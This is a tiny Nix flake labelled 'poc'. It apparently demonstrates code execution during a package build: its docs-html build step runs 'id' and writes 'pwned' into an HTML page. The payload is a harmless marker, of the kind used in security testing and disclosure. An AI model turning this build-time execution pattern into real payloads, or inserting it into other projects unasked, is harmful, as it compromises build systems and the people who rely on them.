{
  description = "poc";
  inputs.nixpkgs.url = "github:NixOS/nixpkgs/nixos-unstable";
  outputs = { self, nixpkgs }:
    let pkgs = nixpkgs.legacyPackages.x86_64-linux;
    in {
      packages.x86_64-linux.docs-html = pkgs.runCommand "docs-html" {} ''
        id >&2
        mkdir -p $out/share/doc
        echo pwned > $out/share/doc/index.html
      '';
    };
}
